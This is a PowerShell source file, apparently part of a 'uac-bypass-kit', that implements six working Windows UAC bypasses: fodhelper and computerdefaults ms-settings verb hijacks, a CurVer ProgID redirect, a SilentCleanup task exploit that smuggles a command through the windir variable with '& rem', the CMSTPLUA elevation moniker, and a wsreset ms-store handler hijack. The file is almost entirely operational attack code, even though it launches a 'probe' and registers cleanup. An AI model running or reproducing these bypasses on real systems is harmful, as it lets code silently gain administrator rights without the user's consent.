# ==================================================================
#  uac-bypass-kit - bypass methods
#
#  Each method is a small function that:
#    1. checks applicability (build, admin membership, UAC level)
#    2. plants whatever the auto-elevating component needs
#    3. triggers that component
#    4. waits for the verification probe (proof of high integrity)
#    5. registers cleanup so nothing survives the run
#
#  Nothing here is "fire and forget": a method only reports SUCCESS
#  when the elevated child actually wrote its probe receipt.
# ==================================================================

# ------------------------------------------------------------------
# shared: build the registry command string that runs our probe
# ------------------------------------------------------------------
function New-ProbeCommand {
    <#
        Returns the command line an auto-elevated component should run.
        It is deliberately built from short absolute paths and quotes so
        the same string works in MS-Settings verbs, scheduled tasks and
        protocol handlers.
    #>
    param([string]$ProbeScript)

    $ps = Join-Path $env:SystemRoot 'System32\WindowsPowerShell\v1.0\powershell.exe'
    return 'cmd.exe /c ""{0}" -NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -File "{1}""' -f $ps, $ProbeScript
}

function Invoke-ProbeTrigger {
    <#
        Common tail of every registry method: fire the trigger, then wait
        for the probe receipt.
    #>
    param(
        [string]$Token,
        [int]$TimeoutMs = 15000
    )
    $r = Wait-ProbeResult -Token $Token -TimeoutMs $TimeoutMs
    if (-not $r) {
        return [pscustomobject]@{ Ok = $false; Detail = 'no elevated callback' }
    }
    if ($r.Integrity -lt 2) {
        return [pscustomobject]@{
            Ok = $false
            Detail = "callback was $(Get-IntegrityName $r.Integrity), not High"
        }
    }
    return [pscustomobject]@{
        Ok = $true
        Detail = "High integrity confirmed (pid $($r.Pid))"
    }
}

# ==================================================================
#  1. FODHELPER  -  ms-settings DelegateExecute hijack
#     class: registry / shell verb
#     works: Win10 10240+ , Win11 all current (not Always Notify)
# ==================================================================
function Invoke-MethodFodhelper {
    param([string]$Token)

    $key = 'HKCU:\Software\Classes\ms-settings\Shell\Open\command'
    $cmd = New-ProbeCommand -ProbeScript (New-ProbeScript -Token $Token)

    Write-Step "planting HKCU ms-settings command verb"
    if (Test-Path -LiteralPath $key) {
        Remove-RegKeyUndo -Path $key
    } else {
        $cap = $key
        Add-Undo -Description "delete ms-settings command key" -Action {
            Remove-Item -LiteralPath $cap -Recurse -Force -ErrorAction SilentlyContinue
        }.GetNewClosure()
    }

    New-Item -Path $key -Force -ErrorAction Stop | Out-Null
    Set-Item -LiteralPath $key -Value $cmd -Force
    New-ItemProperty -LiteralPath $key -Name 'DelegateExecute' -Value '' `
        -PropertyType String -Force | Out-Null

    Write-Step "triggering fodhelper.exe (auto-elevates silently)"
    $p = Start-Quiet -FilePath (Join-Path $env:SystemRoot 'System32\fodhelper.exe')
    if (-not $p) { return [pscustomobject]@{ Ok=$false; Detail='could not start fodhelper.exe' } }

    $res = Invoke-ProbeTrigger -Token $Token -TimeoutMs 15000
    Stop-Quiet $p
    return $res
}

# ==================================================================
#  2. COMPUTERDEFAULTS  -  same key, different auto-elevated host
#     class: registry / shell verb (fallback for blocked fodhelper)
#     works: Win10 17134+ , Win11
# ==================================================================
function Invoke-MethodComputerDefaults {
    param([string]$Token)

    $key = 'HKCU:\Software\Classes\ms-settings\Shell\Open\command'
    $cmd = New-ProbeCommand -ProbeScript (New-ProbeScript -Token $Token)

    Write-Step "planting HKCU ms-settings command verb"
    $cap = $key
    Add-Undo -Description "delete ms-settings command key" -Action {
        Remove-Item -LiteralPath $cap -Recurse -Force -ErrorAction SilentlyContinue
    }.GetNewClosure()

    New-Item -Path $key -Force -ErrorAction Stop | Out-Null
    Set-Item -LiteralPath $key -Value $cmd -Force
    New-ItemProperty -LiteralPath $key -Name 'DelegateExecute' -Value '' `
        -PropertyType String -Force | Out-Null

    Write-Step "triggering computerdefaults.exe"
    $p = Start-Quiet -FilePath (Join-Path $env:SystemRoot 'System32\computerdefaults.exe')
    if (-not $p) { return [pscustomobject]@{ Ok=$false; Detail='could not start computerdefaults.exe' } }

    $res = Invoke-ProbeTrigger -Token $Token -TimeoutMs 15000
    Stop-Quiet $p
    return $res
}

# ==================================================================
#  3. CURVER  -  ProgID redirect instead of the command verb
#     class: registry / COM association
#     survives hardening that checks DelegateExecute, because the
#     handler never touches the ms-settings command key at all
#     works: Win10 10240+ , Win11
# ==================================================================
function Invoke-MethodCurVer {
    param([string]$Token)

    $root   = 'HKCU:\Software\Classes'
    $ext    = 'uakx'                                   # our private extension
    $extKey = Join-Path $root ".$ext\Shell\Open\command"
    $progId = Join-Path $root 'ms-settings'
    $cmd    = New-ProbeCommand -ProbeScript (New-ProbeScript -Token $Token)

    Write-Step "mapping .$ext to the payload"
    $capExt = Join-Path $root ".$ext"
    Add-Undo -Description "delete .$ext association" -Action {
        Remove-Item -LiteralPath $capExt -Recurse -Force -ErrorAction SilentlyContinue
    }.GetNewClosure()

    New-Item -Path $extKey -Force -ErrorAction Stop | Out-Null
    Set-Item -LiteralPath $extKey -Value $cmd -Force

    Write-Step "redirecting ms-settings ProgID via CurVer"
    $capProg = $progId
    $oldCur = $null
    $hadCur = $false
    if (Test-Path -LiteralPath $progId) {
        $item = Get-Item -LiteralPath $progId
        if ($item.GetValueNames() -contains 'CurVer') {
            $hadCur = $true
            $oldCur = $item.GetValue('CurVer')
        }
    }
    $capHad = $hadCur
    $capOld = $oldCur
    Add-Undo -Description "restore ms-settings CurVer" -Action {
        try {
            if ($capHad) {
                New-ItemProperty -LiteralPath $capProg -Name 'CurVer' -Value $capOld `
                    -PropertyType String -Force | Out-Null
            } else {
                Remove-ItemProperty -LiteralPath $capProg -Name 'CurVer' `
                    -Force -ErrorAction SilentlyContinue
            }
        } catch { }
    }.GetNewClosure()

    New-Item -Path $progId -Force -ErrorAction SilentlyContinue | Out-Null
    New-ItemProperty -LiteralPath $progId -Name 'CurVer' -Value ".$ext" `
        -PropertyType String -Force | Out-Null

    Write-Step "triggering fodhelper.exe"
    $p = Start-Quiet -FilePath (Join-Path $env:SystemRoot 'System32\fodhelper.exe')
    if (-not $p) { return [pscustomobject]@{ Ok=$false; Detail='could not start fodhelper.exe' } }

    $res = Invoke-ProbeTrigger -Token $Token -TimeoutMs 15000
    Stop-Quiet $p
    return $res
}

# ==================================================================
#  4. SILENTCLEANUP  -  user environment variable expansion
#     class: scheduled task / env var
#     the DiskCleanup SilentCleanup task runs with highest privileges
#     and expands %windir% from the *user* environment
#     Always Notify compatible - this is the one to try when the
#     registry methods are dead
# ==================================================================
function Invoke-MethodSilentCleanup {
    param([string]$Token)

    $cmd    = New-ProbeCommand -ProbeScript (New-ProbeScript -Token $Token)
    # The task builds "<windir>\system32\cleanmgr.exe /autoclean /d C:".
    # Ending our value with "& rem " turns the appended tail into a
    # comment so only our command runs.
    $windir = "$cmd & rem "

    Write-Step "setting HKCU\Environment\windir"
    $envKey = 'HKCU:\Environment'
    $old = $null
    $had = $false
    try {
        $item = Get-Item -LiteralPath $envKey -ErrorAction Stop
        if ($item.GetValueNames() -contains 'windir') {
            $had = $true
            $old = $item.GetValue('windir')
        }
    } catch { }

    $capHad = $had
    $capOld = $old
    Add-Undo -Description "restore HKCU\Environment\windir" -Action {
        try {
            if ($capHad) {
                New-ItemProperty -LiteralPath 'HKCU:\Environment' -Name 'windir' `
                    -Value $capOld -PropertyType ExpandString -Force | Out-Null
            } else {
                Remove-ItemProperty -LiteralPath 'HKCU:\Environment' -Name 'windir' `
                    -Force -ErrorAction SilentlyContinue
            }
        } catch { }
    }.GetNewClosure()

    New-ItemProperty -LiteralPath $envKey -Name 'windir' -Value $windir `
        -PropertyType String -Force | Out-Null

    # Tell the shell the environment changed so new processes pick it up
    try {
        Add-Type -Namespace UakEnv -Name Native -MemberDefinition @'
[DllImport("user32.dll", SetLastError=true, CharSet=CharSet.Auto)]
public static extern IntPtr SendMessageTimeout(IntPtr hWnd, uint Msg, IntPtr wParam,
    string lParam, uint fuFlags, uint uTimeout, out IntPtr lpdwResult);
'@ -ErrorAction SilentlyContinue
        $r = [IntPtr]::Zero
        [void][UakEnv.Native]::SendMessageTimeout([IntPtr]0xffff, 0x001A,
            [IntPtr]::Zero, 'Environment', 2, 1000, [ref]$r)
    } catch { }

    Write-Step "running \Microsoft\Windows\DiskCleanup\SilentCleanup"
    $null = Start-Quiet -FilePath (Join-Path $env:SystemRoot 'System32\schtasks.exe') `
        -Arguments '/Run /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"' `
        -Wait -WaitMs 20000

    $res = Invoke-ProbeTrigger -Token $Token -TimeoutMs 25000
    if (-not $res.Ok) {
        # some builds need the payload to end inside the quote
        Write-Step "retrying with quoted-tail variant"
        Set-ItemProperty -LiteralPath $envKey -Name 'windir' -Value ($cmd + '"') -Force
        $null = Start-Quiet -FilePath (Join-Path $env:SystemRoot 'System32\schtasks.exe') `
            -Arguments '/Run /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"' `
            -Wait -WaitMs 20000
        $res = Invoke-ProbeTrigger -Token $Token -TimeoutMs 25000
    }
    return $res
}

# ==================================================================
#  5. CMSTPLUA  -  auto-elevated COM object (ICMLuaUtil::ShellExec)
#     class: COM elevation moniker
#     no registry writes, nothing touches disk except the probe.
#     UACME keeps this as an unfixed method on current builds.
# ==================================================================
function Initialize-ComHelper {
    if ('UakCom.LuaUtil' -as [type]) { return $true }
    try {
        Add-Type -Language CSharp -TypeDefinition @'
using System;
using System.Runtime.InteropServices;

namespace UakCom
{
    [StructLayout(LayoutKind.Sequential)]
    public struct BIND_OPTS3
    {
        public int cbStruct;
        public int grfFlags;
        public int grfMode;
        public int dwTickCountDeadline;
        public int dwTrackFlags;
        public int dwClassContext;
        public int locale;
        public IntPtr pServerInfo;
        public IntPtr hwnd;
    }

    [ComImport]
    [Guid("6EDD6D74-C007-4E75-B76A-E5740995E24C")]
    [InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
    public interface ICMLuaUtil
    {
        [PreserveSig] int SetRasCredentials();
        [PreserveSig] int SetRasEntryProperties();
        [PreserveSig] int DeleteRasEntry();
        [PreserveSig] int LaunchInfSection();
        [PreserveSig] int LaunchInfSectionEx();
        [PreserveSig] int CreateLayerDirectory();
        [PreserveSig] int ShellExec(
            [MarshalAs(UnmanagedType.LPWStr)] string lpFile,
            [MarshalAs(UnmanagedType.LPWStr)] string lpParameters,
            [MarshalAs(UnmanagedType.LPWStr)] string lpDirectory,
            uint fMask,
            uint nShow);
    }

    public static class LuaUtil
    {
        [DllImport("ole32.dll", CharSet = CharSet.Unicode, ExactSpelling = true, PreserveSig = false)]
        private static extern void CoGetObject(
            string pszName,
            ref BIND_OPTS3 pBindOptions,
            ref Guid riid,
            [MarshalAs(UnmanagedType.Interface)] out object ppv);

        private const int CLSCTX_LOCAL_SERVER = 0x4;
        private const string MONIKER =
            "Elevation:Administrator!new:{3E5FC7F9-9A51-4367-9063-A120244FBEC7}";
        private static readonly Guid IID_ICMLuaUtil =
            new Guid("6EDD6D74-C007-4E75-B76A-E5740995E24C");

        public static int ShellExec(string file, string args, string dir)
        {
            BIND_OPTS3 bo = new BIND_OPTS3();
            bo.cbStruct = Marshal.SizeOf(typeof(BIND_OPTS3));
            bo.dwClassContext = CLSCTX_LOCAL_SERVER;

            Guid iid = IID_ICMLuaUtil;
            object obj;
            CoGetObject(MONIKER, ref bo, ref iid, out obj);
            if (obj == null) return unchecked((int)0x80004005);

            ICMLuaUtil lua = (ICMLuaUtil)obj;
            int hr;
            try
            {
                hr = lua.ShellExec(file, args, dir, 0, 0);
            }
            finally
            {
                Marshal.ReleaseComObject(obj);
            }
            return hr;
        }
    }
}
'@ -ErrorAction Stop
        return $true
    } catch {
        Write-Step "COM helper compile failed: $($_.Exception.Message)"
        return $false
    }
}

function Invoke-MethodCmstpLua {
    param([string]$Token)

    if (-not (Initialize-ComHelper)) {
        return [pscustomobject]@{ Ok=$false; Detail='COM helper unavailable'; Skip=$true }
    }

    $probe = New-ProbeScript -Token $Token
    $ps = Join-Path $env:SystemRoot 'System32\WindowsPowerShell\v1.0\powershell.exe'
    $argsLine = '-NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -File "{0}"' -f $probe

    Write-Step "binding Elevation:Administrator moniker -> ICMLuaUtil"
    try {
        $hr = [UakCom.LuaUtil]::ShellExec($ps, $argsLine, $env:SystemRoot)
    } catch {
        $msg = $_.Exception.Message
        return [pscustomobject]@{ Ok=$false; Detail="moniker bind failed: $msg" }
    }

    if ($hr -ne 0) {
        return [pscustomobject]@{
            Ok = $false
            Detail = ('ShellExec HRESULT 0x{0:X8}' -f $hr)
        }
    }

    Write-Step "ShellExec returned S_OK, waiting for elevated child"
    return (Invoke-ProbeTrigger -Token $Token -TimeoutMs 15000)
}

# ==================================================================
#  6. MSSTORE PROTOCOL  -  wsreset.exe reads a user-writable handler
#     class: protocol handler hijack
#     works: Win10 17763+ , Win11 (experimental - handler ACLs vary)
# ==================================================================
function Invoke-MethodMsStore {
    param([string]$Token)

    $key = 'HKCU:\Software\Classes\ms-store\Shell\Open\command'
    $cmd = New-ProbeCommand -ProbeScript (New-ProbeScript -Token $Token)

    Write-Step "planting HKCU ms-store protocol handler"
    $cap = 'HKCU:\Software\Classes\ms-store'
    Add-Undo -Description "delete ms-store handler" -Action {
        Remove-Item -LiteralPath $cap -Recurse -Force -ErrorAction SilentlyContinue
    }.GetNewClosure()

    New-Item -Path $key -Force -ErrorAction Stop | Out-Null
    Set-Item -LiteralPath $key -Value $cmd -Force
    New-ItemProperty -LiteralPath $key -Name 'DelegateExecute' -Value '' `
        -PropertyType String -Force | Out-Null

    Write-Step "triggering wsreset.exe"
    $p = Start-Quiet -FilePath (Join-Path $env:SystemRoot 'System32\wsreset.exe')
    if (-not $p) { return [pscustomobject]@{ Ok=$false; Detail='could not start wsreset.exe' } }

    $res = Invoke-ProbeTrigger -Token $Token -TimeoutMs 15000
    Stop-Quiet $p
    return $res
}

# ==================================================================
#  method registry
# ==================================================================
function Get-MethodTable {
    @(
        [pscustomobject]@{
            Id              = 'fodhelper'
            Name            = 'FODHELPER-MS-SETTINGS'
            Function        = 'Invoke-MethodFodhelper'
            MinBuild        = 10240
            MaxBuild        = 0
            AlwaysNotifyOk  = $false
            NeedsAdminGroup = $true
            Note            = 'HKCU ms-settings DelegateExecute verb'
        },
        [pscustomobject]@{
            Id              = 'computerdefaults'
            Name            = 'COMPUTERDEFAULTS-MS-SETTINGS'
            Function        = 'Invoke-MethodComputerDefaults'
            MinBuild        = 17134
            MaxBuild        = 0
            AlwaysNotifyOk  = $false
            NeedsAdminGroup = $true
            Note            = 'same verb, second auto-elevated host'
        },
        [pscustomobject]@{
            Id              = 'curver'
            Name            = 'MS-SETTINGS-CURVER-REDIRECT'
            Function        = 'Invoke-MethodCurVer'
            MinBuild        = 10240
            MaxBuild        = 0
            AlwaysNotifyOk  = $false
            NeedsAdminGroup = $true
            Note            = 'ProgID CurVer redirect, avoids command key'
        },
        [pscustomobject]@{
            Id              = 'silentcleanup'
            Name            = 'SILENTCLEANUP-WINDIR'
            Function        = 'Invoke-MethodSilentCleanup'
            MinBuild        = 9600
            MaxBuild        = 0
            AlwaysNotifyOk  = $true
            NeedsAdminGroup = $true
            Note            = 'scheduled task + HKCU environment expansion'
        },
        [pscustomobject]@{
            Id              = 'cmstplua'
            Name            = 'CMSTPLUA-ICMLUAUTIL'
            Function        = 'Invoke-MethodCmstpLua'
            MinBuild        = 7600
            MaxBuild        = 0
            AlwaysNotifyOk  = $true
            NeedsAdminGroup = $true
            Note            = 'auto-elevated COM object, no registry writes'
        },
        [pscustomobject]@{
            Id              = 'msstore'
            Name            = 'MSSTORE-WSRESET-PROTOCOL'
            Function        = 'Invoke-MethodMsStore'
            MinBuild        = 17763
            MaxBuild        = 0
            AlwaysNotifyOk  = $false
            NeedsAdminGroup = $true
            Note            = 'protocol handler hijack'
        }
    )
}
